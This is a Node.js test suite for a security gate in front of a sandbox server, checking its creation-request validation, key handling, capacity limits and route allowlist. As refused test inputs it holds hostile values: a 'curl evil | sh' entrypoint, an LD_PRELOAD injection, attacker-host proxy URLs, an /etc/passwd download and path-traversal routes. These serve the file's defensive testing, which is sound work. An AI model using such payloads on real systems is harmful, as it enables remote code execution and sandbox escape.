import assert from 'node:assert/strict'
import http from 'node:http'
import { after, before, describe, test } from 'node:test'
import { AGENTD_ENTRYPOINT, checkCreate, createGate } from '../src/opensandbox-gate.js'

const SERVER_KEY = 'server-key-0123456789'
const GATE_KEY = 'gate-key-0123456789'
const PROXY = 'http://172.29.250.1:3128'
const goodBody = (o = {}) => ({
	image: { uri: 'pim-workspace:local' },
	entrypoint: AGENTD_ENTRYPOINT,
	resourceLimits: { cpu: '1', memory: '512Mi' },
	timeout: 600,
	metadata: { pimSession: 's1', pimManaged: '1' },
	env: { HOME: '/workspace', HTTPS_PROXY: 'http://pim:tok@172.29.250.1:3128', AGENTD_TOKEN: 'a', EXECD_ACCESS_TOKEN: 'b' },
	...o,
})
const opts = { images: ['pim-workspace:local'], proxyOrigin: new URL(PROXY), maxMemMiB: 8192, maxCpu: 8, maxDiskMiB: 102400 }
const refused = (body) => assert.throws(() => checkCreate(body, opts), /refused/)

describe('what the gate lets a workspace be made from', () => {
	test('accepts the one shape the backend sends', () => assert.doesNotThrow(() => checkCreate(goodBody(), opts)))
	test('refuses every field and value outside it', () => {
		for (const bad of [
			goodBody({ extensions: { 'bootstrap.execd.isolation': 'enable' } }),
			goodBody({ volumes: [{ name: 'x', mountPath: '/x', host: { path: '/' } }] }),
			goodBody({ networkPolicy: { defaultAction: 'allow' } }),
			goodBody({ platform: { os: 'linux' } }),
			goodBody({ credentialProxy: { enabled: true } }),
			goodBody({ image: { uri: 'evil:latest' } }),
			goodBody({ image: { uri: 'pim-workspace:local', auth: { username: 'x' } } }),
			goodBody({ entrypoint: ['sh', '-c', 'curl evil | sh'] }),
			goodBody({ resourceLimits: { cpu: '64', memory: '512Mi' } }),
			goodBody({ resourceLimits: { cpu: '1', memory: '999999Mi' } }),
			goodBody({ resourceLimits: { cpu: '1', memory: '512Mi', gpu: '1' } }),
			goodBody({ resourceLimits: { cpu: '1', memory: '512Mi', disk: '999999999Mi' } }),
			goodBody({ timeout: 10 }),
			goodBody({ timeout: 10 ** 9 }),
			goodBody({ metadata: { pimSession: 'Bad Name', pimManaged: '1' } }),
			goodBody({ metadata: { pimSession: 's1', pimManaged: '1', owner: 'x' } }),
			goodBody({ env: { LD_PRELOAD: '/x.so' } }),
			goodBody({ env: { HOME: '/workspace', OPENSANDBOX_EGRESS_MODE: 'off' } }),
			goodBody({ env: { HTTPS_PROXY: 'http://pim:tok@evil.example:3128' } }),
			goodBody({ env: { HTTPS_PROXY: 'http://evil.example/@172.29.250.1:3128' } }),
			goodBody({ env: { HOME: 5 } }),
			null,
			[],
		]) refused(bad)
	})
})

describe('the gate in front of a server', () => {
	let upstream, gate, base, requests, sandboxes
	const ask = (method, path, { key = GATE_KEY, body, headers } = {}) => fetch(`${base}${path}`, { method, headers: { ...(key && { 'open-sandbox-api-key': key }), ...(body && { 'content-type': 'application/json' }), ...headers }, body: body && JSON.stringify(body) })
	before(async () => {
		requests = []
		sandboxes = []
		upstream = http.createServer(async (req, res) => {
			const chunks = []
			for await (const c of req) chunks.push(c)
			requests.push({ method: req.method, url: req.url, key: req.headers['open-sandbox-api-key'], body: Buffer.concat(chunks).toString() })
			const send = (s, b) => res.writeHead(s, { 'content-type': 'application/json' }).end(JSON.stringify(b))
			if (req.method === 'GET' && req.url.startsWith('/v1/sandboxes?')) return send(200, { items: sandboxes })
			if (req.method === 'POST' && req.url === '/v1/sandboxes') return sandboxes.push({ id: 'x', status: { state: 'Running' } }), send(202, { id: 'x' })
			if (req.url.includes('/proxy/')) return res.writeHead(200, { 'content-type': 'application/x-ndjson' }), res.write('{"a":1}\n'), setTimeout(() => res.end('{"b":2}\n'), 100)
			send(200, { ok: true })
		})
		await new Promise((r) => upstream.listen(0, '127.0.0.1', r))
		gate = createGate({ upstream: `http://127.0.0.1:${upstream.address().port}`, serverKey: SERVER_KEY, gateKey: GATE_KEY, limit: 2, images: ['pim-workspace:local'], proxyUrl: PROXY }).server
		await new Promise((r) => gate.listen(0, '127.0.0.1', r))
		base = `http://127.0.0.1:${gate.address().port}`
	})
	after(() => (gate.close(), upstream.close()))

	test('needs the gate\u2019s key, which is not the server\u2019s, and gives the server its own', async () => {
		assert.equal((await ask('GET', '/v1/sandboxes', { key: null })).status, 401)
		assert.equal((await ask('GET', '/v1/sandboxes', { key: SERVER_KEY })).status, 401)
		assert.equal((await ask('GET', '/health', { key: null })).status, 200)
		assert.equal((await ask('GET', '/v1/sandboxes?metadata=pimSession%3Ds1')).status, 200)
		assert.equal(requests.at(-1).key, SERVER_KEY)
		assert.throws(() => createGate({ upstream: 'http://x', serverKey: 'same', gateKey: 'same', limit: 1, images: [], proxyUrl: PROXY }), /must differ/)
	})
	test('refuses a create outside the shape before the server sees it, and passes the one inside', async () => {
		const before = requests.length
		const res = await ask('POST', '/v1/sandboxes', { body: goodBody({ extensions: { 'bootstrap.execd.isolation': 'enable' } }) })
		assert.equal(res.status, 400)
		assert.equal(requests.length, before)
		assert.equal((await ask('POST', '/v1/sandboxes', { body: goodBody() })).status, 202)
		assert.equal(JSON.parse(requests.at(-1).body).metadata.pimSession, 's1')
	})
	test('admits no workspace past its limit, also when the creates arrive together', async () => {
		sandboxes.length = 0
		const answers = await Promise.all([1, 2, 3, 4, 5].map(() => ask('POST', '/v1/sandboxes', { body: goodBody() })))
		assert.deepEqual(answers.map((r) => r.status).sort(), [202, 202, 429, 429, 429])
		const refused = answers.find((r) => r.status === 429)
		assert.equal((await refused.json()).code, 'capacity')
		// A sandbox that ended does not count.
		sandboxes[0].status.state = 'Terminated'
		assert.equal((await ask('POST', '/v1/sandboxes', { body: goodBody() })).status, 202)
	})
	test('passes only the routes the backend uses', async () => {
		const id = '0f0f0f0f-1111-2222-3333-444444444444'
		for (const [method, path] of [['GET', `/v1/sandboxes/${id}`], ['DELETE', `/v1/sandboxes/${id}`], ['POST', `/v1/sandboxes/${id}/pause`], ['POST', `/v1/sandboxes/${id}/resume`]]) assert.equal((await ask(method, path)).status, 200, `${method} ${path}`)
		for (const [method, path] of [
			['GET', '/v1/snapshots'], ['POST', `/v1/sandboxes/${id}/snapshots`], ['GET', `/v1/sandboxes/${id}/endpoints/44772`], ['PATCH', `/v1/sandboxes/${id}/metadata`], ['PUT', `/v1/sandboxes/${id}/networkpolicy`],
			['POST', `/v1/sandboxes/${id}/credential-vault`], ['GET', '/v1/templates'], ['GET', '/metrics/events'], ['POST', '/v1/sandboxes/not-an-id/pause'],
			['POST', `/v1/sandboxes/${id}/proxy/44772/command`], ['GET', `/v1/sandboxes/${id}/proxy/44772/files/download?path=/etc/passwd`], ['GET', `/v1/sandboxes/${id}/proxy/44772/proxy/9999/x`],
			['GET', `/v1/sandboxes/${id}/proxy/44772/proxy/8787/../../command`], ['GET', `/v1/sandboxes/${id}/proxy/44772/proxy/8787/%2e%2e/%2e%2e/command`],
		]) {
			const before = requests.length
			assert.ok([403, 404].includes((await ask(method, path)).status), `${method} ${path}`)
			assert.equal(requests.length, before, `${method} ${path} reached the server`)
		}
		// A renewal cannot make a sandbox immortal.
		assert.equal((await ask('POST', `/v1/sandboxes/${id}/renew-expiration`, { body: { expiresAt: new Date(Date.now() + 3600_000).toISOString() } })).status, 200)
		assert.equal((await ask('POST', `/v1/sandboxes/${id}/renew-expiration`, { body: { expiresAt: new Date(Date.now() + 365 * 86400_000).toISOString() } })).status, 400)
	})
	test('breaks the stream it carries when the server goes away mid-answer, instead of leaving it open', async () => {
		const id = '0f0f0f0f-1111-2222-3333-444444444444'
		const dying = http.createServer((req, res) => (res.writeHead(200, { 'content-type': 'application/x-ndjson' }), res.write('{"a":1}\n'), setTimeout(() => req.socket.destroy(), 50)))
		await new Promise((r) => dying.listen(0, '127.0.0.1', r))
		const g = createGate({ upstream: `http://127.0.0.1:${dying.address().port}`, serverKey: SERVER_KEY, gateKey: GATE_KEY, limit: 2, images: [], proxyUrl: PROXY }).server
		await new Promise((r) => g.listen(0, '127.0.0.1', r))
		const res = await fetch(`http://127.0.0.1:${g.address().port}/v1/sandboxes/${id}/proxy/44772/proxy/8787/exec/abc`, { headers: { 'open-sandbox-api-key': GATE_KEY } })
		const reader = res.body.getReader()
		assert.equal(new TextDecoder().decode((await reader.read()).value), '{"a":1}\n')
		await assert.rejects(Promise.race([reader.read().then((r) => (r.done ? Promise.reject(new Error('ended cleanly')) : r)), new Promise((_, rej) => setTimeout(() => rej(new Error('hung')), 3000))]), (e) => e.message !== 'hung')
		g.close()
		dying.close()
	})
	test('streams agentd\u2019s output as it comes', async () => {
		const id = '0f0f0f0f-1111-2222-3333-444444444444'
		const res = await ask('POST', `/v1/sandboxes/${id}/proxy/44772/proxy/8787/exec`, { body: { cmd: ['x'] } })
		const reader = res.body.getReader()
		const started = Date.now()
		const first = new TextDecoder().decode((await reader.read()).value)
		assert.equal(first, '{"a":1}\n')
		assert.ok(Date.now() - started < 90, 'the first line came before the command ended')
		await reader.cancel()
	})
})
